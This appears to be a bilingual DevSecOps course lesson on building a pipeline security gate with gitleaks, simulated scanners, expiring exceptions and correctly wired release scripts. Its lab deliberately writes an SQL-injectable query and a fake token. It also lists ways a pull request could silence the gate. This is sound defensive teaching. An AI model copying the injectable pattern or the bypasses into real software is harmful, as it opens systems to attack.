  <span class="lc-body"><span class="lc-title">GitHub Actions: secure use</span><span class="lc-sub">Tiêm lệnh, quyền, ghim phiên bản.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">GitHub code security docs</span><span class="lc-sub">Quét mã, quét bí mật, tính năng phụ thuộc.</span></span>
</a>
<a class="link-card" href="https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">GitHub Security Lab: preventing pwn requests</span><span class="lc-sub">Mẫu pull_request_target nguy hiểm.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Cài đặt và cách dùng.</span></span>
</a>
<a class="link-card" href="https://github.com/rhysd/actionlint" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">actionlint</span><span class="lc-sub">Công cụ kiểm tệp workflow.</span></span>
</a>
<a class="link-card" href="https://semgrep.dev/docs/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">Semgrep docs</span><span class="lc-sub">Quy tắc SAST.</span></span>
</a>
<a class="link-card" href="https://trivy.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Trivy</span><span class="lc-sub">Máy quét ảnh, tệp và cấu hình.</span></span>
</a>
<a class="link-card" href="https://www.zaproxy.org/docs/" target="_blank" rel="noopener">
  <span class="lc-ico">🕷️</span>
  <span class="lc-body"><span class="lc-title">ZAP docs</span><span class="lc-sub">DAST — chỉ nhắm mục tiêu của chính bạn.</span></span>
</a>
<a class="link-card" href="https://docs.sigstore.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">🔏</span>
  <span class="lc-body"><span class="lc-title">Sigstore docs</span><span class="lc-sub">Ký và kiểm chữ ký.</span></span>
</a>
<a class="link-card" href="https://cyclonedx.org/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">CycloneDX</span><span class="lc-sub">Một định dạng SBOM.</span></span>
</a>
<a class="link-card" href="https://spdx.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">SPDX</span><span class="lc-sub">Định dạng SBOM phổ biến còn lại.</span></span>
</a>
<a class="link-card" href="https://osv.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">🗃️</span>
  <span class="lc-body"><span class="lc-title">OSV</span><span class="lc-sub">Cơ sở dữ liệu lỗ hổng mở.</span></span>
</a>
<a class="link-card" href="https://www.first.org/cvss/" target="_blank" rel="noopener">
  <span class="lc-ico">🌡️</span>
  <span class="lc-body"><span class="lc-title">FIRST CVSS</span><span class="lc-sub">Cách chấm mức nghiêm trọng.</span></span>
</a>
<a class="link-card" href="https://www.first.org/epss/" target="_blank" rel="noopener">
  <span class="lc-ico">🎯</span>
  <span class="lc-body"><span class="lc-title">FIRST EPSS</span><span class="lc-sub">Xác suất bị khai thác trong 30 ngày tới.</span></span>
</a>
<a class="link-card" href="https://openssf.org/" target="_blank" rel="noopener">
  <span class="lc-ico">🤝</span>
  <span class="lc-body"><span class="lc-title">OpenSSF</span><span class="lc-sub">Tổ chức về bảo mật mã nguồn mở.</span></span>
</a>
<a class="link-card" href="https://scorecard.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">✅</span>
  <span class="lc-body"><span class="lc-title">OpenSSF Scorecard</span><span class="lc-sub">Chấm tự động thói quen bảo mật của một kho.</span></span>
</a>
<a class="link-card" href="https://www.openpolicyagent.org/docs/latest/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Open Policy Agent</span><span class="lc-sub">Bộ máy chính sách viết thành mã.</span></span>
</a>
<a class="link-card" href="https://www.conftest.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">📏</span>
  <span class="lc-body"><span class="lc-title">Conftest</span><span class="lc-sub">Kiểm chính sách cho tệp cấu hình.</span></span>
</a>
</div>
`,
    },
    {
      title: "Start here (2/2) — What you can do after this course, roles, and the learning path|||Bắt đầu tại đây (2/2) — Học xong làm được gì, vị trí công việc, và lộ trình",
      slug: "dso-0-9-bat-dau-hoc-xong",
      type: "LESSON",
      isFreePreview: true,
      description: "Các vị trí dùng DevSecOps, nền cần có, lộ trình và nhịp học, cùng một cổng bảo mật thu nhỏ bạn tự chạy: đỏ, sửa, rồi xanh.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 0 · Lesson 0.9 · Start here (2/2)</span>
<h2>The goal of this course is one thing you can show: a pipeline that can say no</h2>
<p class="lead">Which jobs use this knowledge, what will you be able to build, what do you need first, and how do you study without giving up? You will also run a miniature version of the final product today: it turns red, you fix it, it turns green.</p>
<h3>Without this knowledge: one afternoon at an internship</h3>
<p>This story is <strong>made up</strong>, but each step is a situation you can plausibly meet. You are in week one on an outsourcing project. A <strong>pipeline</strong> (the chain of automatic steps that runs after you push code) turns red on your pull request (a request to merge your change). The log says a secret was found.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">14:00</span><span class="lz-t">Delete the line</span><span class="lz-d">You remove the key and push again. Still red: the old commit still holds it.</span></div>
<div class="lz-step"><span class="lz-k">15:00</span><span class="lz-t">Silence the scanner</span><span class="lz-d">You search the web and add an ignore line. Green. The key still works.</span></div>
<div class="lz-step"><span class="lz-k">16:00</span><span class="lz-t">Reviewer asks</span><span class="lz-d">“Did you revoke it? Who did you tell?” You have no answer.</span></div></div>
<p>Nothing here required advanced hacking. What was missing is a small amount of knowledge: what the red means, which action comes first, and who decides on an exception. That is what this course trains. The everyday picture: a fire alarm rings, and the wrong reflex is to remove its battery.</p>
<p>The same shape of problem exists on cuongthai.com, outside security. On 18/08/2026 a backend image was built with the wrong Dockerfile: build green, push green, container swap green, then the backend restarted forever and the API returned 502 for about seven minutes. The lesson recorded then was “a green build does not mean the image runs”. For this course, add: a green build does not mean it is safe either. Green only means <em>the checks you wrote</em> passed.</p>
<div class="note-ct">The attack stories (Codecov, xz-utils, tj-actions and others) are already in <a href="/courses/devsecops/learn?lessonSlug=dso-0-8-bat-dau-tai-day">lesson 0.8</a>; they are not retold here.</div>
<h3>Three job titles, and two roles you can have sooner</h3>
<p>Think of an apartment building. One person designs the shared gates and card readers for everyone. One person inspects each flat’s locks and tells the owner what is weak. One person wires the whole security routine into daily operation. Software teams split the work in a similar way. <strong>Titles and borders differ between companies</strong>, so always read the job description, not the title.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">DevSecOps Engineer</div><div class="lz-nsub">Puts security checks into the pipeline and keeps them usable: which tool runs where, what blocks, where results go.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Application Security (AppSec) Engineer</div><div class="lz-nsub">Looks inside the application: reviews design and code, judges whether a finding is really exploitable, teaches developers how to fix it.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Platform Engineer</div><div class="lz-nsub">Builds the shared internal platform (templates, reusable workflows, runners, deploy path) so that product teams get safe defaults without thinking about them.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Intern / Junior DevOps with security awareness</div><div class="lz-nsub">Your realistic first target: read a red pipeline, fix the simple cases, report the rest with evidence.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Security champion (not a job title)</div><div class="lz-nsub">A developer in a product team who is the first contact for security questions. Details in <a href="/courses/devsecops/learn?lessonSlug=dso-1-4-champions">lesson 1.4</a>.</div></div></div></div>
<p>See the difference on one single finding: “a library used by the project has a published vulnerability”.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Platform</span><span class="lz-t">Provides the check</span><span class="lz-d">The shared workflow already runs dependency scanning for every repo.</span></div>
<div class="lz-step"><span class="lz-k">DevSecOps</span><span class="lz-t">Sets the rule</span><span class="lz-d">Decides this severity blocks a release and creates a ticket with an owner.</span></div>
<div class="lz-step"><span class="lz-k">AppSec</span><span class="lz-t">Judges the risk</span><span class="lz-d">Checks whether the vulnerable function is reachable from user input.</span></div>
<div class="lz-step"><span class="lz-k">Developer</span><span class="lz-t">Fixes</span><span class="lz-d">Upgrades, runs tests, the scan turns green.</span></div></div>
<p>In a small team one person wears all four hats. In your own project that person is you, which is a good way to practise each hat. For career maps, see the <a href="/roadmap/devops">DevOps roadmap</a> and the <a href="/roadmap/cyber-security">cyber security roadmap</a>.</p>
<h3>What you will be able to build</h3>
<p>The product of the course is a pipeline with security gates for <em>your own</em> project. A <strong>gate</strong> is a check that is allowed to stop the next step, like a ticket gate that stays shut. A check that only prints a message is a <strong>warning</strong>, not a gate.</p>
<table><thead><tr><th>Where</th><th>What you will set up</th><th>Chapter</th><th>Evidence you can show</th></tr></thead><tbody><tr><td>Your machine, before commit</td><td>A secret check in a hook</td><td>2</td><td>A commit that gets refused</td></tr>
<tr><td>Pull request</td><td>SAST (reads code without running it) and SCA (checks third-party libraries)</td><td>3, 4</td><td>A red check, then green after the fix</td></tr>
<tr><td>Build</td><td>Image and infrastructure-file scanning</td><td>5</td><td>A written policy for what blocks</td></tr>
<tr><td>Temporary test environment</td><td>DAST (probes the running app) on your own app only</td><td>6</td><td>A report with a reproduced bug</td></tr>
<tr><td>Release</td><td>SBOM (ingredient list), signature, provenance (certificate of origin)</td><td>7</td><td>A verification that fails on a tampered file</td></tr>
<tr><td>The pipeline itself and after release</td><td>Least privilege, written policy, fix deadlines and numbers</td><td>8–10</td><td>Before/after of your workflow</td></tr></tbody></table>
<p>The same idea fits other CI systems. A project at an outsourcing company may require Jenkins, GitLab or Azure DevOps because the customer chose it. Learn the <em>gate</em>, and the syntax becomes a lookup.</p>
<h3>Run it yourself, step 1: check your tools</h3>
<p>Make an empty folder, for example <code>dso09</code>, save each file of this lesson there under exactly the name shown, and run the commands inside that folder. First <code>00-kiem-nen.mjs</code>. It needs Node 22.18 or newer. Only Git and gitleaks are required today; the other tools may be missing. <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">Lesson 0.1</a> (still being written) will walk through the full lab setup.</p>
<p><strong>Install gitleaks now.</strong> On macOS with Homebrew, run the first command below. On Linux or Windows, download the archive for your system and processor from the official <a href="https://github.com/gitleaks/gitleaks/releases">gitleaks Releases page</a>, unpack it, and put the <code>gitleaks</code> program (<code>gitleaks.exe</code> on Windows) in a folder listed in <code>PATH</code> (the list of folders your terminal searches for commands). Open a new terminal and check with <code>gitleaks version</code>: it must print a version number (this lesson used 8.30.1). Check Git the same way with <code>git --version</code>.</p>
<pre><code class="language-bash">brew install gitleaks   # macOS only
gitleaks version</code></pre>
<pre><code class="language-javascript">// Do you have the tools? It only asks for versions: no install, no network.
import { execFileSync } from 'node:child_process';

const tools = [
  ['git', ['--version'], 'chapter 0-2'],
  ['gitleaks', ['version'], 'chapter 2'],
  ['shellcheck', ['--version'], 'chapter 5, 8'],
  ['actionlint', ['-version'], 'chapter 8'],
  ['openssl', ['version'], 'chapter 7'],
];

const [major, minor] = process.versions.node.split('.').map(Number);
const nodeOk = major &gt; 22 || (major === 22 &amp;&amp; minor &gt;= 18);
console.log(&#96;node        &#36;{nodeOk ? 'OK     ' : 'TOO OLD'} &#36;{process.versions.node}&#96;);

for (const [name, args, where] of tools) {
  try {
    const text = execFileSync(name, args, { encoding: 'utf8' });
    const version = text.match(/&#92;d+&#92;.&#92;d+&#92;.&#92;d+/)?.[0] ?? '?';
    console.log(&#96;&#36;{name.padEnd(11)} OK      &#36;{version}&#96;);
  } catch {
    console.log(&#96;&#36;{name.padEnd(11)} MISSING (needed in &#36;{where})&#96;);
  }
}</code></pre>
<pre><code class="language-bash">node 00-kiem-nen.mjs</code></pre>
<div class="out">node        OK      26.8.1
git         OK      2.51.1
gitleaks    OK      8.30.1
shellcheck  OK      0.11.0
actionlint  OK      1.7.12
openssl     OK      4.1.0</div>
<p>Those versions are from the authoring machine (macOS arm64). Yours will differ.</p>
<h3>Step 2: a small project with three flaws, and a gate that says no</h3>
<p>This is the whole course in miniature. <code>01-tao-du-an.mjs</code> creates a tiny LabFlow with a secret in code, a <strong>SQL injection</strong> (user text glued into a database query, so the user can change the query) and an old dependency. Everything is fake and stays in <code>tmp/</code>.</p>
<pre><code class="language-javascript">// Creates a "LabFlow mini" in tmp/dso09-labflow with three deliberate flaws. FAKE data only.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import { randomBytes } from 'node:crypto';

const dir = 'tmp/dso09-labflow';
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(&#96;&#36;{dir}/src&#96;, { recursive: true });

// Flaw 1: string concatenation into SQL
fs.writeFileSync(&#96;&#36;{dir}/src/rooms.js&#96;, [
  'export function findRoom(db, name) {',
  '  return db.prepare("SELECT id, name FROM rooms WHERE name = &#92;'" + name + "&#92;'").all();',
  '}',
  '',
].join('&#92;n'));

// Flaw 2: a FAKE token, assembled AT RUN TIME so it is not written in this lesson
const fake = ['gh', 'p_'].join('') + randomBytes(18).toString('hex');
fs.writeFileSync(&#96;&#36;{dir}/src/config.js&#96;, &#96;export const githubToken = "&#36;{fake}";&#92;n&#96;);

// Flaw 3: a "vulnerable" dependency (package name and advisory id are FAKE)
fs.writeFileSync(&#96;&#36;{dir}/package-lock.json&#96;, JSON.stringify({
  name: 'labflow-mini', lockfileVersion: 3,
  packages: {
    '': { name: 'labflow-mini', dependencies: { 'demo-upload': '^1.0.0' } },
    'node_modules/demo-upload': { version: '1.2.0' },
  },
}, null, 2) + '&#92;n');

const git = (...a) =&gt; execFileSync('git', ['-C', dir, ...a], { stdio: 'pipe' });
git('init', '-q', '-b', 'main');
git('config', 'user.name', 'Student');
git('config', 'user.email', 'student@example.invalid');
git('add', '.');
git('commit', '-q', '-m', 'first version');
console.log('created', dir, 'with 1 commit');</code></pre>
<p>The gate needs two small data files. <code>policy.json</code> says what blocks and which exceptions exist. An <strong>exception</strong> is a written permission to ignore one finding for a limited time, like a temporary parking pass: it has a reason, an approver and an end date.</p>
<pre><code class="language-json">{
  "block": ["secret", "sast:high", "sca:critical", "sca:high"],
  "exceptions": [
    {
      "id": "DEMO-2026-0001",
      "reason": "upload route is disabled until the fix is released",
      "approvedBy": "team-lead",
      "expires": "2026-12-31"
    }
  ]
}</code></pre>
<p><code>advisories.json</code> is a fake list of published vulnerabilities (an <strong>advisory</strong> is a security notice about one flaw):</p>
<pre><code class="language-json">[
  { "id": "DEMO-2026-0001", "package": "demo-upload", "fixedIn": "1.3.0", "severity": "high" }
]</code></pre>
<p>Now the gate, <code>02-cong.mjs</code>. Real gitleaks scans history. The other two checks are deliberately crude <strong>simulations</strong>: they know one pattern and one fake list, and miss almost everything a real tool finds.</p>
<pre><code class="language-javascript">// A tiny security gate. gitleaks is REAL; the "SAST" and "SCA" parts are very crude SIMULATIONS.
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { spawnSync } from 'node:child_process';

const here = path.dirname(fileURLToPath(import.meta.url));
const dir = process.argv[2] ?? 'tmp/dso09-labflow';
const today = process.argv[3] ?? new Date().toISOString().slice(0, 10);
const read = (f) =&gt; JSON.parse(fs.readFileSync(f, 'utf8'));
const policy = read(&#96;&#36;{here}/policy.json&#96;);
const findings = [];

// Gate 1: secrets anywhere in Git history (real gitleaks)
const report = &#96;&#36;{path.resolve(dir)}.gitleaks.json&#96;;
const g = spawnSync('gitleaks', ['git', '--no-banner', '--redact', '--log-level', 'error',
  '--report-format', 'json', '--report-path', report, dir]);
if (g.error || ![0, 1].includes(g.status)) {
  console.log('gitleaks did not run -&gt; gate FAILS (never pass silently)');
  process.exit(2);
}
for (const l of read(report)) findings.push({ kind: 'secret', id: l.RuleID, where: &#96;&#36;{l.File}:&#36;{l.StartLine}&#96; });

// Gate 2: SIMULATED SAST — only finds concatenation into a SELECT
const sources = fs.readdirSync(&#96;&#36;{dir}/src&#96;, { recursive: true }).filter((f) =&gt; /&#92;.(js|ts)$/.test(f));
for (const f of sources.sort()) {
  fs.readFileSync(&#96;&#36;{dir}/src/&#36;{f}&#96;, 'utf8').split('&#92;n').forEach((line, i) =&gt; {
    if (/prepare&#92;(.*SELECT.*["'&#96;]&#92;s*&#92;+/.test(line))
      findings.push({ kind: 'sast:high', id: 'sql-concat', where: &#96;src/&#36;{f}:&#36;{i + 1}&#96; });
  });
}

// Gate 3: SIMULATED SCA — compares the lockfile with a FAKE advisory list
const lock = read(&#96;&#36;{dir}/package-lock.json&#96;);
const older = (a, b) =&gt; a.localeCompare(b, 'en', { numeric: true }) &lt; 0; // only valid for plain x.y.z
for (const a of read(&#96;&#36;{here}/advisories.json&#96;)) {
  const got = lock.packages[&#96;node_modules/&#36;{a.package}&#96;]?.version;
  if (got &amp;&amp; older(got, a.fixedIn))
    findings.push({ kind: &#96;sca:&#36;{a.severity}&#96;, id: a.id, where: &#96;&#36;{a.package}@&#36;{got}&#96; });
}

// Decide: block, warn, or covered by a time-limited exception
console.log('MÔ PHỎNG (không phải Semgrep/Trivy/OSV-Scanner thật) — gitleaks thì thật');
console.log(&#96;date used for exceptions: &#36;{today}&#96;);
let blocked = 0;
for (const f of findings) {
  const ex = policy.exceptions.find((e) =&gt; e.id === f.id);
  let verdict = policy.block.includes(f.kind) ? 'BLOCK' : 'WARN';
  let note = '';
  if (ex &amp;&amp; ex.expires &gt;= today) { verdict = 'EXCEPT'; note = &#96; (until &#36;{ex.expires}, by &#36;{ex.approvedBy})&#96;; }
  else if (ex) note = &#96; (exception expired &#36;{ex.expires})&#96;;
  if (verdict === 'BLOCK') blocked++;
  console.log(&#96;&#36;{verdict.padEnd(6)} &#36;{f.kind.padEnd(9)} &#36;{f.id.padEnd(14)} &#36;{f.where}&#36;{note}&#96;);
}
console.log(&#96;findings: &#36;{findings.length}, blocking: &#36;{blocked}&#96;);
console.log(blocked ? 'GATE: RED' : 'GATE: GREEN');
process.exitCode = blocked ? 1 : 0;</code></pre>
<pre><code class="language-bash">node 01-tao-du-an.mjs
node 02-cong.mjs tmp/dso09-labflow 2026-12-08
echo $?</code></pre>
<p>The last argument fixes “today” so that your result matches this page even if you study later. Without it the gate uses the real date.</p>
<div class="out">created tmp/dso09-labflow with 1 commit
MÔ PHỎNG (không phải Semgrep/Trivy/OSV-Scanner thật) — gitleaks thì thật
date used for exceptions: 2026-12-08
BLOCK  secret    github-pat     src/config.js:1
BLOCK  sast:high sql-concat     src/rooms.js:2
EXCEPT sca:high  DEMO-2026-0001 demo-upload@1.2.0 (until 2026-12-31, by team-lead)
findings: 3, blocking: 2
GATE: RED
exit code: 1</div>
<p>Read it line by line (<code>MÔ PHỎNG</code> in the first line means SIMULATION): two findings block, one is covered by an exception and says until when and who approved it. The last line, <code>GATE: RED</code>, is for people; machines read the exit code.</p>
<div class="callout warn"><p><strong>About the <code>exit code:</code> line.</strong> <code>02-cong.mjs</code> does <em>not</em> print it: its own output stops at <code>GATE: …</code>. The authoring machine added that line when it recorded the output. To see the number yourself, run <code>echo $?</code> immediately after the gate (in PowerShell: <code>$LASTEXITCODE</code>). You will see just <code>1</code> or <code>0</code>. Run it before any other command, because it always reports the most recent one. <code>exit code: 1</code> is how a program tells CI “I failed”; CI stops on it.</p></div>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Input</span><span class="lz-t">Repo + policy</span><span class="lz-d">Code, history, lockfile (exact installed versions).</span></div>
<div class="lz-step"><span class="lz-k">Checks</span><span class="lz-t">Three scanners</span><span class="lz-d">Each produces findings in one common shape.</span></div>
<div class="lz-step"><span class="lz-k">Decide</span><span class="lz-t">BLOCK / WARN / EXCEPT</span><span class="lz-d">The rule lives in a file, not in someone’s memory.</span></div>
<div class="lz-step"><span class="lz-k">Output</span><span class="lz-t">Exit code</span><span class="lz-d">0 continues, non-zero stops the pipeline.</span></div></div>
<h3>Step 3: fix, rescan, and meet the part that deleting does not solve</h3>
<p><code>03-sua.mjs</code> uses a <strong>parameterised query</strong> (the value is sent separately from the query text) and reads the token from an environment variable.</p>
<pre><code class="language-javascript">// Fix the SQL and take the token out of the code. On purpose: Git history is NOT touched yet.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';

const dir = 'tmp/dso09-labflow';
fs.writeFileSync(&#96;&#36;{dir}/src/rooms.js&#96;, [
  'export function findRoom(db, name) {',
  '  return db.prepare("SELECT id, name FROM rooms WHERE name = ?").all(name);',
  '}',
  '',
].join('&#92;n'));
fs.writeFileSync(&#96;&#36;{dir}/src/config.js&#96;, 'export const githubToken = process.env.GITHUB_TOKEN;&#92;n');
execFileSync('git', ['-C', dir, 'commit', '-qam', 'fix sql, read token from env']);
console.log('committed the fix');</code></pre>
<pre><code class="language-bash">node 03-sua.mjs
node 02-cong.mjs tmp/dso09-labflow 2026-12-08
echo $?</code></pre>
<p>As in step 2, the <code>exit code:</code> lines in the recorded output come from the authoring machine, not from the gate. Your <code>echo $?</code> (PowerShell: <code>$LASTEXITCODE</code>) shows the same number.</p>
<div class="out">committed the fix
MÔ PHỎNG (không phải Semgrep/Trivy/OSV-Scanner thật) — gitleaks thì thật
date used for exceptions: 2026-12-08
BLOCK  secret    github-pat     src/config.js:1
EXCEPT sca:high  DEMO-2026-0001 demo-upload@1.2.0 (until 2026-12-31, by team-lead)
findings: 2, blocking: 1
GATE: RED
exit code: 1</div>
<p>The SQL finding is gone. The secret is <strong>still red</strong>, although the file no longer contains it, because it lives in the first commit. Like a password written on the company noticeboard and then wiped: someone may already have photographed it.</p>
<div class="callout danger"><p><strong>Order matters:</strong> first <strong>revoke or rotate</strong> the secret (make the old one stop working and issue a new one), tell the person in charge, check usage logs. Only then deal with the history and the scanner.</p></div>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>: removing a secret from the whole history, and what that cannot undo. Here the new part is what the gate does after revocation.</p></div>
<p>Once the old key is dead, <code>04-chap-nhan-lich-su.mjs</code> records the <strong>fingerprint</strong> (an id of that exact finding: commit, file, rule, line) in <code>.gitleaksignore</code>. In a real repository you commit that file, with review.</p>
<pre><code class="language-javascript">// AFTER the token has been revoked (here it is fake), record the old finding fingerprint in .gitleaksignore.
import fs from 'node:fs';

const dir = 'tmp/dso09-labflow';
const leaks = JSON.parse(fs.readFileSync(&#96;&#36;{dir}.gitleaks.json&#96;, 'utf8'));
fs.writeFileSync(&#96;&#36;{dir}/.gitleaksignore&#96;,
  '# revoked first; see incident note&#92;n' + leaks.map((l) =&gt; l.Fingerprint).join('&#92;n') + '&#92;n');
console.log('ignored fingerprints:', leaks.length);</code></pre>
<pre><code class="language-bash">node 04-chap-nhan-lich-su.mjs
node 02-cong.mjs tmp/dso09-labflow 2026-12-08
echo $?
node 02-cong.mjs tmp/dso09-labflow 2027-01-01
echo $?</code></pre>
<div class="out">ignored fingerprints: 1
MÔ PHỎNG (không phải Semgrep/Trivy/OSV-Scanner thật) — gitleaks thì thật
date used for exceptions: 2026-12-08
EXCEPT sca:high  DEMO-2026-0001 demo-upload@1.2.0 (until 2026-12-31, by team-lead)
findings: 1, blocking: 0
GATE: GREEN
exit code: 0
MÔ PHỎNG (không phải Semgrep/Trivy/OSV-Scanner thật) — gitleaks thì thật
date used for exceptions: 2027-01-01
BLOCK  sca:high  DEMO-2026-0001 demo-upload@1.2.0 (exception expired 2026-12-31)
findings: 1, blocking: 1
GATE: RED
exit code: 1</div>
<p>Green on 2026-12-08, red again on 2027-01-01 with no code change: the exception expired. This is intended. An exception without an end date becomes a permanent hole that nobody remembers.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — silencing is not fixing.</strong> Adding a fingerprint to the ignore file before revoking the key turns the pipeline green while the key still works. And the policy file is not the only way to turn green: see the list right below.</p></div>
<p>Everything the gate reads lives in the same repository, so one pull request can change the code <em>and</em> the judge. With the file layout of step 5, all of these need an owner’s approval:</p>
<table><thead><tr><th>File</th><th>How a pull request could turn itself green</th></tr></thead><tbody><tr><td><code>security/policy.json</code></td><td>Adds its own exception, or removes a kind from <code>block</code>.</td></tr>
<tr><td><code>security/advisories.json</code></td><td>Deletes the advisory or lowers its severity.</td></tr>
<tr><td><code>security/gate.mjs</code></td><td>Changes the program so it always exits 0.</td></tr>
<tr><td><code>.gitleaksignore</code>, <code>.gitleaks.toml</code></td><td>Ignores the new finding (the first by fingerprint, the second by configuration).</td></tr>
<tr><td><code>.github/</code> (workflows and <code>CODEOWNERS</code>)</td><td>Removes the gate step or <code>needs</code>, or removes the owner.</td></tr></tbody></table>
<p><code>.github/CODEOWNERS</code> names who must look (replace <code>@OWNER</code> with a real account or team that has write access):</p>
<pre><code class="language-text">/security/         @OWNER
/.gitleaksignore   @OWNER
/.gitleaks.toml    @OWNER
/.github/          @OWNER</code></pre>
<div class="callout danger"><p><strong>The CODEOWNERS file alone blocks nothing</strong>: it only requests a review. In the branch rules for <code>main</code>, require a pull request before merging and turn on <strong>Require review from Code Owners</strong>. The author cannot approve their own pull request, so this needs a second person. Even then, a line comment <code>gitleaks:allow</code> in any source file hides that line from gitleaks; add <code>--ignore-gitleaks-allow</code> to the gitleaks command if your team does not want that.</p></div>
<h3>Step 4: a gate that is not wired up stops nothing</h3>
<p>A script that turns red is only half of a gate. The other half is that the next step <strong>obeys</strong>. Compare these two release scripts. Save them as <code>truoc-phat-hanh-loi.sh</code> and <code>truoc-phat-hanh.sh</code>.</p>
<pre><code class="language-bash">#!/bin/sh
# BROKEN version: run the gate, then release
cd $1
node security/gate.mjs . | tee gate.log
echo "releasing $(git rev-parse --short HEAD)"</code></pre>
<pre><code class="language-bash">#!/bin/sh
# FIXED version: a red gate stops everything
set -eu
cd "$1"
if ! node security/gate.mjs . &gt;gate.log 2&gt;&amp;1; then
  cat gate.log
  echo "gate is red, nothing is released" &gt;&amp;2
  exit 1
fi
echo "releasing $(git rev-parse --short HEAD)"</code></pre>
<p>Run against a project whose gate always fails (both scripts were executed for real):</p>
<p>This harness is <code>11-cong-bi-lot.mjs</code>. Save it next to the two scripts and run it with <code>node</code> (it needs <code>sh</code>; on Windows use Git Bash or WSL).</p>
<pre><code class="language-javascript">// Runs BOTH scripts for real against a project whose fake gate is always red.
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { spawnSync, execFileSync } from 'node:child_process';

const here = path.dirname(fileURLToPath(import.meta.url));
const dir = path.resolve('tmp/dso09-phat-hanh');
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(&#96;&#36;{dir}/security&#96;, { recursive: true });
fs.writeFileSync(&#96;&#36;{dir}/security/gate.mjs&#96;, "console.log('GATE: RED');&#92;nprocess.exitCode = 1;&#92;n");
const git = (...a) =&gt; execFileSync('git', ['-C', dir, ...a], { stdio: 'pipe' });
git('init', '-q');
git('-c', 'user.name=Student', '-c', 'user.email=student@example.invalid', 'commit', '-q', '--allow-empty', '-m', 'x');

for (const f of ['truoc-phat-hanh-loi.sh', 'truoc-phat-hanh.sh']) {
  console.log(&#96;== &#36;{f}&#96;);
  const r = spawnSync('sh', [&#96;&#36;{here}/&#36;{f}&#96;, dir], { encoding: 'utf8' });
  process.stdout.write(r.stdout + r.stderr);
  console.log(&#96;exit code: &#36;{r.status}&#96;);
}</code></pre>
<div class="out">== truoc-phat-hanh-loi.sh
GATE: RED
releasing 9ee3bc0
exit code: 0
== truoc-phat-hanh.sh
GATE: RED
gate is red, nothing is released
exit code: 1</div>
<p>The broken one printed <code>GATE: RED</code> and released anyway with exit code 0. There are <strong>two separate mistakes</strong>, and fixing only one still lets the release through:</p>
<ul><li><strong>Nothing reacts to a failure.</strong> There is no <code>set -e</code> (stop the script when a command fails), no <code>if</code> and no <code>|| exit</code>. A shell script simply runs the next line after a failed command. Removing <code>| tee gate.log</code> alone changes nothing: <code>echo</code> still runs and the script exits 0.</li><li><strong>The pipe hides the failure.</strong> In a shell <strong>pipe</strong> (<code>a | b</code>), the exit code is that of the last command, here <code>tee</code> (it copies text to the screen and to a file), which succeeded. So adding only <code>set -e</code> still lets it through. <code>pipefail</code> (an option that makes the whole pipe fail when any command in it fails) is what closes this.</li></ul>
<table><thead><tr><th>Change to the broken script</th><th>Releases with a red gate?</th><th>Exit code</th></tr></thead><tbody><tr><td>Remove the pipe only</td><td>Yes</td><td>0</td></tr>
<tr><td>Add <code>set -e</code> only</td><td>Yes</td><td>0</td></tr>
<tr><td>Add <code>|| exit 1</code> after the pipe</td><td>Yes</td><td>0</td></tr>
<tr><td>Add <code>set -eo pipefail</code> (run with <code>bash</code>)</td><td>No</td><td>1</td></tr></tbody></table>
<p>These four cases were run for real with <code>bash</code>. Use <code>bash</code> for <code>pipefail</code>, because not every <code>sh</code> supports it. The fixed script above takes the other route: no pipe at all, and an <code>if</code> that checks the gate itself. <code>shellcheck</code> (a checker for shell scripts) was then run for real:</p>
<pre><code class="language-bash">shellcheck -f gcc truoc-phat-hanh-loi.sh
echo $?
shellcheck -f gcc truoc-phat-hanh.sh
echo $?</code></pre>
<p>In the recorded output, the <code>== file-name</code> and <code>exit code:</code> lines were added by a wrapper script on the authoring machine; shellcheck does not print them. <strong>A clean file prints nothing at all</strong>. Use <code>echo $?</code> (PowerShell: <code>$LASTEXITCODE</code>) right after each command to see the exit code: 0 for clean, 1 when there are remarks.</p>
